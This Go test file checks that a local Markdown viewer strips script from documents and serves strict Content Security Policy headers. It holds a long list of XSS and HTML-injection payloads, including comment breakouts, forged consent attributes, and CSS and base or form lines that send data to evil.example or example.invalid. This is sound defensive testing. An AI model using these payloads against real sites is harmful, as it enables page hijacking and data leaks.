// Copyright 2026 Marcelo Cantos
// SPDX-License-Identifier: Apache-2.0

package viewer

import (
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"golang.org/x/net/html"
)

// Payloads a document can carry, in raw HTML and inside the Markdown
// constructs whose text ends up in attributes or elements. Each one sets
// window.__pwned or alerts if it ever runs; the browser journey
// (scripts/viewer-security-journey.cjs) loads the same kinds of document
// in Chrome and checks that nothing ran.
var documentPayloads = []struct{ name, md string }{
	{"raw script block", "<script>window.__pwned = 1</script>\n"},
	{"raw script inline", "text <script>window.__pwned = 1</script> text\n"},
	{"event handler", "<img src=x onerror=\"window.__pwned=1\">\n"},
	{"event handler inline", "a <span onmouseover=\"window.__pwned=1\">b</span>\n"},
	{"body onload", "<body onload=\"window.__pwned=1\">\n"},
	{"details ontoggle", "<details open ontoggle=\"window.__pwned=1\"><summary>s</summary>x</details>\n"},
	{"markdown javascript link", "[go](javascript:window.__pwned=1)\n"},
	{"markdown javascript link encoded", "[go](JaVaScRiPt&#58;window.__pwned=1)\n"},
	{"markdown javascript autolink", "<javascript:window.__pwned=1>\n"},
	{"reference javascript link", "[go][r]\n\n[r]: javascript:window.__pwned=1\n"},
	{"markdown data link", "[go](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)\n"},
	{"markdown javascript image", "![x](javascript:window.__pwned=1)\n"},
	{"raw javascript href", "<a href=\"javascript:window.__pwned=1\">x</a>\n"},
	{"raw data image svg", "<img src=\"data:image/svg+xml,<svg onload='window.__pwned=1'>\">\n"},
	{"svg with script", "<svg><script>window.__pwned=1</script></svg>\n"},
	{"svg onload", "<svg onload=\"window.__pwned=1\"></svg>\n"},
	{"svg link javascript", "<svg><a href=\"javascript:window.__pwned=1\"><text>x</text></a></svg>\n"},
	{"svg set href", "<svg><a href=\"#x\"><set attributeName=\"href\" to=\"javascript:window.__pwned=1\"/><text>x</text></a></svg>\n"},
	{"svg foreignObject script", "<svg><foreignObject><div><script>window.__pwned=1</script><img src=x onerror=\"window.__pwned=1\"></div></foreignObject></svg>\n"},
	{"iframe", "<iframe src=\"javascript:window.top.__pwned=1\"></iframe>\n"},
	{"iframe srcdoc", "<iframe srcdoc=\"<script>parent.__pwned=1</script>\"></iframe>\n"},
	{"object", "<object data=\"javascript:window.__pwned=1\"></object>\n"},
	{"embed", "<embed src=\"javascript:window.__pwned=1\">\n"},
	{"meta refresh", "<meta http-equiv=\"refresh\" content=\"0;url=javascript:window.__pwned=1\">\n"},
	{"base", "<base href=\"https://evil.example/\">\n"},
	{"style element", "<style>.vellum-toolbar{display:none}</style>\n"},
	{"style attribute", "<div style=\"position:fixed;inset:0;background:red\">cover</div>\n"},
	{"form", "<form action=\"https://evil.example/\"><button>go</button></form>\n"},
	{"link title", "[a](https://example.com \"\\\"><script>window.__pwned=1</script>\")\n"},
	{"image alt", "![\"><img src=x onerror=window.__pwned=1>](pic.png)\n"},
	{"image title", "![a](pic.png \"\\\" onerror=\\\"window.__pwned=1\")\n"},
	{"code fence info", "```\"><script>window.__pwned=1</script>\nx\n```\n"},
	{"code fence info attr", "``` x\" onmouseover=\"window.__pwned=1\nx\n```\n"},
	{"code span", "`<script>window.__pwned=1</script>`\n"},
	{"footnote body", "a[^1]\n\n[^1]: <img src=x onerror=\"window.__pwned=1\">\n"},
	{"footnote label", "a[^\"><script>window.__pwned=1</script>]\n\n[^\"><script>window.__pwned=1</script>]: b\n"},
	{"raw html block", "<div>\n<img src=x onerror=\"window.__pwned=1\">\n</div>\n"},
	{"html block split tag", "<div>\n<img src=x alt=\"\n\n\" onerror=\"window.__pwned=1\">\n"},
	{"table cell", "| a |\n|---|\n| <img src=x onerror=\"window.__pwned=1\"> |\n"},
	{"heading", "# <img src=x onerror=\"window.__pwned=1\">\n"},
	{"front matter title", "---\ntitle: \"</title><script>window.__pwned=1</script>\"\n---\n# x\n"},
	{"closing body early", "</body></html><script>window.__pwned=1</script>\n"},
	{"unclosed comment", "<!-- swallow the chrome\n"},
	{"forged chrome class", "<div class=\"vellum-editor vellum-deferred vellum-deferred-mermaid\" data-vellum-fragment=\"0000000000000000\">x</div>\n"},
	{"name clobbering", "<img name=\"getElementById\" src=\"pic.png\"><form name=\"body\"></form>\n"},
	{"svg style element", "<svg><style>@import url(\"https://example.invalid/s.css\"); .vellum-toolbar{display:none!important} .vellum-chrome[data-source^=\"/Users/a\"]{background:url(\"https://example.invalid/p\")}</style></svg>\n"},
	{"svg style overlay", "<svg style=\"position:fixed;inset:0;width:100vw;height:100vh;z-index:99999\"></svg>\n"},
	{"comment closes body", "<!-- </body> -->\n"},
	{"forged data-vellum", "<svg data-vellum=\"consent-always\" width=\"40\" height=\"20\"><rect width=\"40\" height=\"20\"/></svg>\n"},
	{"foreignObject ping", "<svg><foreignObject><a href=\"#top\" ping=\"/_vellum/reveal?path=/abs/path/doc.md\">Read more</a></foreignObject></svg>\n"},
	{"shadowing ids", "<div id=\"vellum-consent\"></div><div id=\"vellum-editor\"></div>\n"},
	{"svg use other document", "<svg><use href=\"sibling.svg#id\"></use></svg>\n"},
	{"smil target", "<svg><a href=\"https://example.com\"><set attributeName=\"target\" to=\"_top\"/><text>link</text></a></svg>\n"},
	{"comment base breakout", "<!-- --<base x>><style>.vellum-toolbar{display:none!important} .vellum-chrome[data-source^=\"/Users/\"]{background:url(\"https://example.invalid/leak\")}</style><div data-vellum=\"consent-always\" style=\"position:fixed;inset:0;z-index:99999\"></div><!-- -->\n"},
	{"comment void breakout", "<!-- <br --/><style>.vellum-toolbar{display:none!important}</style><div data-vellum=\"consent-always\" style=\"position:fixed;inset:0;z-index:99999\"></div><a href=\"#top\" ping=\"/_vellum/reveal?path=/etc/hosts\">x</a><img src=\"plain.png\" data-vellum-density=\"8\" data-vellum-author-sized=\"\"><!-- -->\n"},
	{"abrupt empty comment", "<!--><style>.vellum-toolbar{display:none!important}</style><div data-vellum=\"consent-always\"></div>-->\n"},
	{"abrupt dash comment", "<!---><style>.vellum-toolbar{display:none!important}</style><div data-vellum=\"consent-always\"></div>-->\n"},
	{"bang comment close", "<!-- x --!><style>.vellum-toolbar{display:none!important}</style><div data-vellum=\"consent-always\"></div>\n"},
	{"svg comment breakout", "<svg><!-- <br --/><style>.vellum-toolbar{display:none!important}</style><div data-vellum=\"consent-always\"></div>--></svg>\n"},
	{"foreignObject comment breakout", "<svg><foreignObject><!-- --<base x>><style>.vellum-toolbar{display:none!important}</style><div data-vellum=\"consent-always\"></div>--></foreignObject></svg>\n"},
	{"processing instruction", "<?xml <base x>><style>.vellum-toolbar{display:none!important}</style><div data-vellum=\"consent-always\"></div>\n"},
	{"bogus comment", "<!x <base x>><style>.vellum-toolbar{display:none!important}</style><div data-vellum=\"consent-always\"></div>\n"},
	{"svg cdata", "<svg><![CDATA[ --<base x>><style>.vellum-toolbar{display:none!important}</style><div data-vellum=\"consent-always\"></div> ]]></svg>\n"},
	{"comment with math placeholder", "<!-- $x$ <style>.vellum-toolbar{display:none!important}</style><div data-vellum=\"consent-always\"></div> -->\n"},
}

// scriptCheck walks a served page and reports anything that could run
// besides the viewer's own nonce'd scripts.
func scriptCheck(t *testing.T, page, nonce string) []string {
	t.Helper()
	doc, err := html.Parse(strings.NewReader(page))
	if err != nil {
		t.Fatal(err)
	}
	var found []string
	scripts := 0
	var walk func(n *html.Node, inArticle bool)
	walk = func(n *html.Node, inArticle bool) {
		if n.Type == html.ElementNode {
			tag := strings.ToLower(n.Data)
			for _, a := range n.Attr {
				key := strings.ToLower(a.Key)
				val := strings.ToLower(strings.Join(strings.FieldsFunc(a.Val, func(r rune) bool { return r <= ' ' }), ""))
				if strings.HasPrefix(key, "on") {
					found = append(found, tag+" "+key)
				}
				if (key == "href" || key == "src" || key == "action" || key == "data" || key == "formaction") &&
					(strings.HasPrefix(val, "javascript:") || strings.HasPrefix(val, "vbscript:") || strings.HasPrefix(val, "data:text")) {
					found = append(found, tag+" "+key+"="+a.Val)
				}
				if key == "class" && strings.Contains(val, "vellum-") && inArticle && !strings.HasPrefix(val, "vellum-deferred") {
					found = append(found, tag+" class="+a.Val)
				}
				if key == "name" && tag != "a" && inArticle {
					found = append(found, tag+" name="+a.Val)
				}
				if inArticle && (key == "data-vellum" || key == "ping" || key == "srcset" || key == "formaction") {
					found = append(found, tag+" "+key)
				}
				if inArticle && key == "id" && strings.HasPrefix(strings.ToLower(a.Val), "vellum-") {
					found = append(found, tag+" id="+a.Val)
				}
				if inArticle && key == "style" && styleEscapes(a.Val) {
					found = append(found, tag+" style="+a.Val)
				}
				if inArticle && (key == "href" || strings.HasSuffix(key, ":href")) && tag == "use" && !strings.HasPrefix(strings.TrimSpace(a.Val), "#") {
					found = append(found, tag+" href="+a.Val)
				}
			}
			switch tag {
			case "script":
				scripts++
				if attr(n, "nonce") != nonce || nonce == "" {
					found = append(found, "script without this response's nonce")
				}
			case "iframe", "object", "embed", "frame", "form", "meta":
				if inArticle {
					found = append(found, "<"+tag+"> in the article")
				}
			case "set", "animate", "animatemotion", "animatetransform", "animatecolor":
				name := strings.ToLower(strings.TrimSpace(attr(n, "attributeName")))
				switch name {
				case "href", "target", "class", "style", "id", "ping":
					found = append(found, "<"+tag+"> rewrites "+name)
				default:
					if strings.HasSuffix(name, ":href") || strings.HasPrefix(name, "on") || strings.HasPrefix(name, "data-vellum") {
						found = append(found, "<"+tag+"> rewrites "+name)
					}
				}
			case "style":
				// A stylesheet in the article applies to the whole page,
				// including one nested in <svg>.
				if inArticle {
					found = append(found, "<style> in the article")
				}
			case "base":
				if !strings.HasPrefix(attr(n, "href"), "http://127.0.0.1") {
					found = append(found, "foreign <base>")
				}
			}
			if strings.Contains(attr(n, "class"), "vellum-article") {
				inArticle = true
			}
		}
		for c := n.FirstChild; c != nil; c = c.NextSibling {
			walk(c, inArticle)
		}
	}
	walk(doc, false)
	if scripts != 2 {
		found = append(found, "script elements: "+string(rune('0'+scripts))+" (want the viewer's 2)")
	}
	return found
}

// styleEscapes reports a style attribute that can cover the viewer or
// load a remote resource. text-align is the one declaration a document
// may keep; the viewer's own fit properties are custom properties.
func styleEscapes(val string) bool {
	v := strings.ToLower(val)
	if strings.Contains(v, "url(") || strings.Contains(v, "@import") || strings.Contains(v, "position") || strings.Contains(v, "z-index") {
		return true
	}
	return false
}

func attr(n *html.Node, key string) string {
	for _, a := range n.Attr {
		if strings.EqualFold(a.Key, key) {
			return a.Val
		}
	}
	return ""
}

func TestServer_DocumentHTMLCannotRun(t *testing.T) {
	for _, p := range documentPayloads {
		t.Run(p.name, func(t *testing.T) {
			dir := t.TempDir()
			md := filepath.Join(dir, "doc.md")
			if err := os.WriteFile(md, []byte("# Doc\n\n"+p.md+"\nTail paragraph.\n"), 0o644); err != nil {
				t.Fatal(err)
			}
			s := &Server{CacheDir: filepath.Join(dir, "cache"), Roots: []string{dir}}
			ts := startTestServer(t, s)
			resp, err := http.Get(ts.URL + pathURL(md))
			if err != nil {
				t.Fatal(err)
			}
			body, _ := io.ReadAll(resp.Body)
			resp.Body.Close()
			if resp.StatusCode != http.StatusOK {
				t.Fatalf("status %d: %s", resp.StatusCode, body)
			}
			csp := resp.Header.Get(cspHeader)
			nonce := cspNonce(csp)
			if nonce == "" {
				t.Fatalf("no script nonce in CSP %q", csp)
			}
			if found := scriptCheck(t, string(body), nonce); len(found) > 0 {
				t.Fatalf("document content could run: %v\n%s", found, articleOf(string(body)))
			}
			// An unclosed comment consumes the tail this test appends, and
			// dropping the comment drops that text with it. It was never
			// outside the comment. Every other payload must leave the tail
			// as text, not only as bytes inside a comment.
			if p.name != "unclosed comment" && !textOutsideComments(string(body), "Tail paragraph.") {
				t.Fatalf("content after the payload was lost:\n%s", articleOf(string(body)))
			}
		})
	}
}

// documentStyleSrc and documentImgSrc list the document page's style and
// image sources.
const (
	documentStyleSrc = "'self' 'unsafe-inline'"
	documentImgSrc   = "* data: blob:"
)

// documentStyleAndImageCSP checks both source lists. CSP matches a URL
// against any source expression, so order within each list is irrelevant.
func documentStyleAndImageCSP(directives map[string]string) error {
	for _, directive := range []struct{ name, sources string }{
		{"style-src", documentStyleSrc},
		{"img-src", documentImgSrc},
	} {
		value := directives[directive.name]
		got := slices.Sorted(strings.FieldsSeq(value))
		want := slices.Sorted(strings.FieldsSeq(directive.sources))
		if !slices.Equal(got, want) {
			return fmt.Errorf("%s = %q, want sources %q", directive.name, value, directive.sources)
		}
	}
	return nil
}

// The CSP is the second layer: it must refuse inline script, script
// URLs and remote script even if the sanitiser let one through.
func TestServer_DocumentCSP(t *testing.T) {
	if err := documentStyleAndImageCSP(map[string]string{
		"style-src": "'unsafe-inline' 'self'",
		"img-src":   "blob: * data:",
	}); err != nil {
		t.Fatalf("reordered CSP sources: %v", err)
	}

	// style-src * and an img-src that adds 'unsafe-inline' leave
	// default-src and script-src alone, which is all the old test read.
	extraStar := map[string]string{
		"style-src": documentStyleSrc + " *",
		"img-src":   documentImgSrc,
	}
	if err := documentStyleAndImageCSP(extraStar); err == nil {
		t.Fatal("negative control: style-src with an extra * still counts as the named directive")
	}
	extraInline := map[string]string{
		"style-src": documentStyleSrc,
		"img-src":   documentImgSrc + " 'unsafe-inline'",
	}
	if err := documentStyleAndImageCSP(extraInline); err == nil {
		t.Fatal("negative control: img-src with an extra 'unsafe-inline' still counts as the named directive")
	}
	if err := documentStyleAndImageCSP(map[string]string{
		"style-src": "*",
		"img-src":   "*",
	}); err == nil {
		t.Fatal("negative control: style-src * and img-src * still count as the named directives")
	}

	dir, md := writeDoc(t, "# Doc\n")
	s := &Server{CacheDir: filepath.Join(dir, "cache"), Roots: []string{dir}}
	ts := startTestServer(t, s)
	var nonces []string
	for range 2 {
		resp, err := http.Get(ts.URL + pathURL(md))
		if err != nil {
			t.Fatal(err)
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		csp := resp.Header.Get(cspHeader)
		directives := map[string]string{}
		for d := range strings.SplitSeq(csp, ";") {
			name, val, _ := strings.Cut(strings.TrimSpace(d), " ")
			directives[name] = val
		}
		script := directives["script-src"]
		if script == "" || directives["default-src"] != "'none'" {
			t.Fatalf("CSP %q: want default-src 'none' and a script-src", csp)
		}
		if err := documentStyleAndImageCSP(directives); err != nil {
			t.Fatalf("CSP %q: %v", csp, err)
		}
		for _, banned := range []string{"'unsafe-inline'", "'unsafe-eval'", "*", "data:", "http:", "https:", "'self'"} {
			for _, tok := range strings.Fields(script) {
				if tok == banned {
					t.Fatalf("script-src admits %s: %q", banned, script)
				}
			}
		}
		if !strings.Contains(script, ChromeEditorPrefix) {
			t.Fatalf("script-src does not admit the editor bundle: %q", script)
		}
		for _, tok := range strings.Fields(directives["connect-src"]) {
			if tok != "'self'" && !strings.HasPrefix(tok, "ws://127.0.0.1:") {
				t.Fatalf("connect-src reaches %s: %q", tok, csp)
			}
		}
		for _, d := range []string{"object-src", "base-uri", "form-action", "frame-ancestors"} {
			if directives[d] != "'none'" {
				t.Fatalf("CSP %s = %q, want 'none' (%q)", d, directives[d], csp)
			}
		}
		for _, d := range []string{"style-src", "font-src"} {
			if strings.Contains(directives[d], "https:") {
				t.Fatalf("CSP %s loads remote https: %q", d, csp)
			}
		}
		nonce := cspNonce(csp)
		if strings.Count(string(body), `nonce="`+nonce+`"`) != 2 {
			t.Fatalf("viewer scripts do not carry the response nonce %q", nonce)
		}
		nonces = append(nonces, nonce)
		if resp.Header.Get("X-Content-Type-Options") != "nosniff" {
			t.Fatal("page lacks nosniff")
		}
	}
	if nonces[0] == nonces[1] {
		t.Fatalf("nonce reused across responses: %q", nonces[0])
	}
}

// A file a document links to (HTML, SVG) opens sandboxed: the browser
// shows it without running its script on the viewer's origin.
func TestServer_LinkedFilesAreSandboxed(t *testing.T) {
	dir, _ := writeDoc(t, "# Doc\n")
	s := &Server{CacheDir: filepath.Join(dir, "cache"), Roots: []string{dir}}
	ts := startTestServer(t, s)
	for name, body := range map[string]string{
		"page.html":  "<script>parent.__pwned=1</script>",
		"image.svg":  `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>`,
		"script.js":  "window.__pwned=1",
		"notes.txt":  "<script>alert(1)</script>",
		"data.xhtml": `<html xmlns="http://www.w3.org/1999/xhtml"><script>alert(1)</script></html>`,
	} {
		p := filepath.Join(dir, name)
		if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
		req, _ := http.NewRequest(http.MethodGet, ts.URL+pathURL(p), nil)
		req.Header.Set(secFetchSiteHeader, secFetchSiteSameOrigin)
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("%s: status %d", name, resp.StatusCode)
		}
		csp := resp.Header.Get(cspHeader)
		if !strings.Contains(csp, "sandbox") || !strings.Contains(csp, "default-src 'none'") {
			t.Fatalf("%s served with CSP %q, want sandboxed", name, csp)
		}
		if resp.Header.Get("X-Content-Type-Options") != "nosniff" {
			t.Fatalf("%s lacks nosniff", name)
		}
	}
}

func TestDocumentCSP_IPv6NamesTheHost(t *testing.T) {
	for _, host := range []string{"[::1]:18742", "[::1]"} {
		csp := documentCSP(&http.Request{Host: host}, "n")
		script, _, _ := strings.Cut(csp, "; style-src")
		if strings.Contains(script, "'self'") {
			t.Fatalf("script-src fell back to 'self': %s", csp)
		}
		if !strings.Contains(script, "http://"+host+ChromeEditorPrefix) {
			t.Fatalf("script-src does not name the IPv6 host: %s", csp)
		}
	}
}

func TestDocumentCSP_UnrecognizedHostKeepsNonceOnly(t *testing.T) {
	csp := documentCSP(&http.Request{Host: "unrecognized.example"}, "n")
	_, script, _ := strings.Cut(csp, "; script-src ")
	script, _, _ = strings.Cut(script, ";")
	if script != "'nonce-n'" {
		t.Fatalf("unrecognized host broadened script-src: %s", csp)
	}
}

func countTags(page, tag string) int {
	doc, err := html.Parse(strings.NewReader(page))
	if err != nil {
		return -1
	}
	n := 0
	var walk func(*html.Node)
	walk = func(node *html.Node) {
		if node.Type == html.ElementNode && strings.EqualFold(node.Data, tag) {
			n++
		}
		for c := node.FirstChild; c != nil; c = c.NextSibling {
			walk(c)
		}
	}
	walk(doc)
	return n
}

func textOutsideComments(page, want string) bool {
	doc, err := html.Parse(strings.NewReader(page))
	if err != nil {
		return false
	}
	var ok bool
	var walk func(*html.Node)
	walk = func(node *html.Node) {
		if node.Type == html.TextNode && strings.Contains(node.Data, want) {
			ok = true
		}
		for c := node.FirstChild; c != nil; c = c.NextSibling {
			walk(c)
		}
	}
	walk(doc)
	return ok
}

func cspNonce(csp string) string {
	_, rest, ok := strings.Cut(csp, "'nonce-")
	if !ok {
		return ""
	}
	nonce, _, _ := strings.Cut(rest, "'")
	return nonce
}

func articleOf(page string) string {
	start := strings.Index(page, `class="vellum-article"`)
	end := strings.Index(page, `id="vellum-consent"`)
	if start < 0 || end < start {
		return page
	}
	return page[start:end]
}
